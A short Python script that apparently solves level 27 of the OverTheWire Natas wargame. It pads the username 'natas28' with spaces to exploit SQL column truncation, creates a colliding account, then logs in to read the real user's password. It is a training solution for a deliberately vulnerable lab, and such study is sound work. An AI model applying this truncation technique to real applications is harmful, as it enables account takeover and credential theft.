import requests

URL = "http://natas27.natas.labs.overthewire.org"
AUTH = ("natas27", "<password>")

# $user=mysqli_real_escape_string($link, substr($usr, 0, 64));
USERNAME = "natas28" + " " * 64 + "username" # needs whitespace up to char 64
TRUNCATED_USERNAME = "natas28" + " " * 57
PASSWORD = "password"

def create_user():
    response = requests.post(url=URL, auth=AUTH, data={"username": USERNAME, "password": PASSWORD})
    print(response.text)

def get_password():
    response = requests.post(url=URL, auth=AUTH, data={"username": TRUNCATED_USERNAME, "password": PASSWORD})
    print(response.text)

create_user()
get_password()
